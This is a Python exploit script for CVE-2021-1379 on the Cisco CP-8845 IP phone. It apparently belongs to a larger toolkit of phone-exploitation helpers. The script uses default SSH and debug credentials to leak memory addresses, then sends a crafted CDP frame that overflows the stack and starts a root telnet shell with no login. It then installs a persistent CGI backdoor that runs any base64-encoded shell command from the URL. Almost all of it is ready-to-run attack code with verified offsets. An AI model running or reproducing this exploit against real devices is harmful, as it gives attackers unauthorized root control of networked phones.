#!/usr/bin/env python3
"""
cdp8845.py — CVE-2021-1379 (CDP Port ID TLV stack overflow) -> root CGI
backdoor on the Cisco CP-8845 (SIP firmware 11.7.1.17).

This is the 8845 counterpart of helpers/cve-2023-20078.py (7841): after it
returns, the phone runs the same root CGI backdoor on :8080 that every
downstream pipeline script uses (helpers/phone.py pcmd).

Primitive chain (all offsets verified on live 65.11-7-1-17 firmware):
  1. The CDP Port ID TLV (type 3) has no upper length bound in cdpRcvParse:
     its value is memcpy'd to parse_struct+0x61 with an arbitrary length,
     overrunning cdpRcvPkt's locals and saved registers.
  2. The overrun redirects a post-parse memcpy(cdpCache + k*0x154, ...) into
     planting a 0x154-byte ROP cell inside the cdp process's 8 MB thread-stack
     region (a writable region leaked from /proc/<cdp_pid>/maps).
  3. The saved sp/lr overwritten by the same overrun pivot the epilogue onto
     that cell: r0 = &command, pc = libc system -> system("telnetd ...").

ASLR bypass: cdp_base/libc_base/region come from the authorized debugsh
session (ssh root:cisco -> login debug:debug -> debugsh), read via a pty —
no third-party modules needed (stdlib os.forkpty + select).

The phone must be FULLY booted (ssh :22 accepting, ~110 s after power-on).
Idempotent: if the CGI backdoor is already alive, does nothing.

Usage (root required for AF_PACKET):
    python3 helpers/cdp8845.py --iface eth0 [--phone-ip 192.168.0.114]
                               [--mac ac:7e:8a:b6:da:0c] [--src 00:0c:29:a7:db:d5]
"""

import argparse
import base64
import fcntl
import os
import pty
import re
import select
import socket
import struct
import subprocess
import sys
import termios
import time
import urllib.error
import urllib.request

# --- exploit constants (verified on 65.11-7-1-17) ---
CDPCACHE_OFF = 0x5b978
CELL_SIZE    = 0x154
CMD_INCELL   = 0x61
SYSTEM_OFF   = 0x3bffc
POP_R0_PC    = 0x11bce0

OFF_LOCAL56   = 249
OFF_LOCAL50   = 255
OFF_FREEARG   = 275
OFF_ZEROWRITE = 283
OFF_SAVED_SP  = 323
OFF_SAVED_LR  = 327
PAYLOAD_LEN   = 332

LLC_SNAP_CDP = bytes.fromhex("aaaa0300000c") + b"\x20\x00"
CDP_TLV_PORT_ID = 3

SSH_OPTS = [
    "-tt",
    "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
    "-o", "KexAlgorithms=+diffie-hellman-group1-sha1,diffie-hellman-group14-sha1",
    "-o", "HostKeyAlgorithms=+ssh-rsa", "-o", "MACs=+hmac-sha1",
    "-o", "Ciphers=+aes128-cbc,aes256-cbc",
    "-o", "PreferredAuthentications=password", "-o", "PubkeyAuthentication=no",
    "-o", "NumberOfPasswordPrompts=1", "-o", "ConnectTimeout=15",
]

BACKDOOR = """#!/bin/sh
mkdir -p /tmp/www/cgi-bin
printf '#!/bin/sh\\necho "Content-Type: text/plain"\\necho\\necho "$QUERY_STRING" | base64 -d | /bin/sh 2>&1\\n' > /tmp/www/cgi-bin/x.cgi
chmod +x /tmp/www/cgi-bin/x.cgi
pidof httpd >/dev/null || busybox httpd -p {port} -h /tmp/www
echo INSTALL_DONE
"""


# ---------- CDP frame ----------
def cisco_checksum(data):
    if len(data) % 2:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) + data[i + 1]
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def cdp_tlv(ttype, value):
    return struct.pack("!HH", ttype, len(value) + 4) + value


def build_payload(cdp_base, libc_base, region, cmd):
    target = (region + 0x8000) & ~3
    k = (target - cdp_base - CDPCACHE_OFF) // CELL_SIZE
    target = cdp_base + CDPCACHE_OFF + k * CELL_SIZE
    cmd_addr = target + CMD_INCELL + 8
    cmd_b = cmd.encode()
    assert len(cmd_b) + 1 <= CELL_SIZE - CMD_INCELL - 8, "command too long"

    p = bytearray(PAYLOAD_LEN)
    p[0:4] = struct.pack("<I", cmd_addr)                 # -> r0
    p[4:8] = struct.pack("<I", libc_base + SYSTEM_OFF)   # -> pc
    p[8:8 + len(cmd_b)] = cmd_b
    p[OFF_LOCAL56:OFF_LOCAL56 + 2] = struct.pack("<H", 1)
    p[OFF_LOCAL50:OFF_LOCAL50 + 4] = struct.pack("<i", k - 6)
    p[OFF_FREEARG:OFF_FREEARG + 4] = struct.pack("<I", 0)          # free(0)
    p[OFF_ZEROWRITE:OFF_ZEROWRITE + 4] = struct.pack("<I", target + 0x100)
    p[OFF_SAVED_SP:OFF_SAVED_SP + 4] = struct.pack("<I", target + CMD_INCELL)
    p[OFF_SAVED_LR:OFF_SAVED_LR + 4] = struct.pack("<I", libc_base + POP_R0_PC)
    return bytes(p), target, k


def build_frame(dst_mac, src_mac, tlvs):
    pdu = struct.pack("!BBH", 2, 180, 0) + tlvs
    csum = cisco_checksum(pdu)
    pdu = struct.pack("!BBH", 2, 180, csum) + tlvs
    p = LLC_SNAP_CDP + pdu
    assert len(p) % 2 == 0, "PDU must be even length"
    return dst_mac + src_mac + struct.pack("!H", len(p)) + p


def send_frame(iface, fr):
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    try:
        s.bind((iface, 0))
        s.send(fr)
    finally:
        s.close()


# ---------- debugsh leak (ssh via pty, stdlib only) ----------
def _pty_expect(fd, pats, timeout):
    buf = b""
    end = time.time() + timeout
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.3)
        if r:
            try:
                buf += os.read(fd, 65536)
            except OSError:
                break
        for i, pat in enumerate(pats):
            if re.search(pat, buf):
                return i, buf
    return -1, buf


def debugsh_run(host, cmds, timeout=120):
    """ssh root:cisco -> login debug:debug -> debugsh; run cmds; return output."""
    pid, fd = pty.fork()
    if pid == 0:
        os.execvp("ssh", ["ssh"] + SSH_OPTS + ["root@%s" % host])
        os._exit(127)
    try:
        fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack("HHHH", 50, 140, 0, 0))
        outs = []
        i, _ = _pty_expect(fd, [rb"[Pp]assword:"], 40)
        if i < 0:
            raise RuntimeError("no ssh password prompt (phone booted? ssh :22 open?)")
        os.write(fd, b"cisco\n")
        i, _ = _pty_expect(fd, [rb"login:"], 30)
        if i < 0:
            raise RuntimeError("no inner login prompt")
        os.write(fd, b"debug\n")
        i, _ = _pty_expect(fd, [rb"[Pp]assword:"], 20)
        if i < 0:
            raise RuntimeError("no debug password prompt")
        os.write(fd, b"debug\n")
        i, _ = _pty_expect(fd, [rb">"], 30)
        if i < 0:
            raise RuntimeError("no debugsh prompt")
        for c in cmds:
            os.write(fd, c.encode() + b"\n")
            i, buf = _pty_expect(fd, [rb"DEBUG>"], timeout)
            outs.append(buf.decode("utf-8", "replace"))
            if i < 0:
                raise RuntimeError("no prompt after: %s" % c)
        return outs
    finally:
        try:
            os.close(fd)
        except OSError:
            pass
        try:
            os.waitpid(pid, os.WNOHANG)
        except ChildProcessError:
            pass


def leak_bases(host):
    out = debugsh_run(host, ["show process"])[0]
    pid = next((l.split()[1] for l in out.splitlines()
                if "cdp enable" in l and len(l.split()) > 1), None)
    if not pid:
        raise RuntimeError("cdp process not found via debugsh 'show process'")
    maps = debugsh_run(host, ["cat /proc/%s/maps" % pid])[0]
    base, region = {}, None
    for line in maps.splitlines():
        m = re.match(r"([0-9a-f]+)-([0-9a-f]+) (\S+) \S+ \S+ \S+\s*(\S*)", line)
        if not m:
            continue
        a, b, perm, path = int(m.group(1), 16), int(m.group(2), 16), m.group(3), m.group(4)
        if path.startswith("/") and path not in base:
            base[path] = a
        if perm == "rw-p" and not path and (b - a) >= 0x700000 and region is None:
            region = a
    return base["/usr/sbin/cdp"], base["/lib/libc-2.13.so"], region


# ---------- telnet bootstrap ----------
def telnet_exec(host, port, cmds, settle=2.0):
    s = socket.create_connection((host, port), timeout=10)
    s.settimeout(1.0)
    try:
        def drain(t):
            end = time.time() + t
            while time.time() < end:
                try:
                    s.recv(4096)
                except socket.timeout:
                    pass
                except OSError:
                    break
        drain(1)
        for c in cmds:
            s.sendall(c.encode() + b"\n")
            drain(settle)
    finally:
        s.close()


# ---------- backdoor ----------
def cgi_alive(ip, port, timeout=5):
    url = "http://%s:%d/cgi-bin/x.cgi?%s" % (
        ip, port, base64.b64encode(b"echo PONG").decode())
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace").strip() == "PONG"
    except Exception:
        return False


def phone_mac(phone_ip):
    """Resolve the phone's MAC from the neighbor table."""
    out = subprocess.run(["ip", "neigh", "show", phone_ip],
                         capture_output=True, text=True).stdout
    m = re.search(r"lladdr ((?:[0-9a-f]{2}:?){6})", out)
    if not m:
        return None
    return m.group(1).replace(":", "")


def exploit(iface, phone_ip, cgi_port=8080, mac=None, src="000c29a7dbd5"):
    if cgi_alive(phone_ip, cgi_port):
        print("[*] Backdoor already alive — nothing to do.")
        return True

    mac = mac or phone_mac(phone_ip)
    if not mac:
        sys.exit("[!] phone MAC unknown: pass --mac or make the phone appear "
                 "in `ip neigh` (e.g. ping it first)")
    mac_b = bytes.fromhex(mac.replace(":", ""))

    print("[*] leaking cdp/libc bases over debugsh (phone must be fully booted)...")
    cdp_base, libc_base, region = leak_bases(phone_ip)
    print("[*] leaked: cdp=%#x libc=%#x region=%#x" % (cdp_base, libc_base, region))

    cmd = "/bin/busybox telnetd -l /bin/sh -p 9999; sleep 100000"
    payload, target, k = build_payload(cdp_base, libc_base, region, cmd)
    tlvs = (cdp_tlv(1, b"attacker")
            + cdp_tlv(CDP_TLV_PORT_ID, payload)
            + cdp_tlv(0, b""))
    fr = build_frame(mac_b, bytes.fromhex(src.replace(":", "")), tlvs)
    send_frame(iface, fr)
    print("[*] CDP frame sent (%d B), plant=%#x k=%d" % (len(fr), target, k))

    print("[*] waiting for telnetd :9999 ...")
    deadline = time.time() + 20
    while time.time() < deadline:
        try:
            socket.create_connection((phone_ip, 9999), timeout=2).close()
            break
        except OSError:
            time.sleep(1)
    else:
        sys.exit("[!] telnetd never came up — re-run once the phone is fully booted")

    b64 = base64.b64encode(BACKDOOR.format(port=cgi_port).encode()).decode()
    telnet_exec(phone_ip, 9999, ["echo %s | base64 -d | sh" % b64])
    if cgi_alive(phone_ip, cgi_port):
        print("[+] Root CGI shell ready on %s:%d" % (phone_ip, cgi_port))
        return True
    sys.exit("[!] backdoor not answering after install — check /tmp/www on the phone")


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[1])
    ap.add_argument("--iface", required=True, help="host interface on the phone's LAN")
    ap.add_argument("--phone-ip", default="192.168.0.114")
    ap.add_argument("--mac", default=None, help="phone MAC (default: from ip neigh)")
    ap.add_argument("--src", default="000c29a7dbd5", help="source MAC for the CDP frame")
    ap.add_argument("--cgi-port", type=int, default=8080)
    a = ap.parse_args()
    if os.geteuid() != 0:
        sys.exit("[!] needs root for AF_PACKET raw sending")
    exploit(a.iface, a.phone_ip, a.cgi_port, a.mac, a.src)


if __name__ == "__main__":
    main()
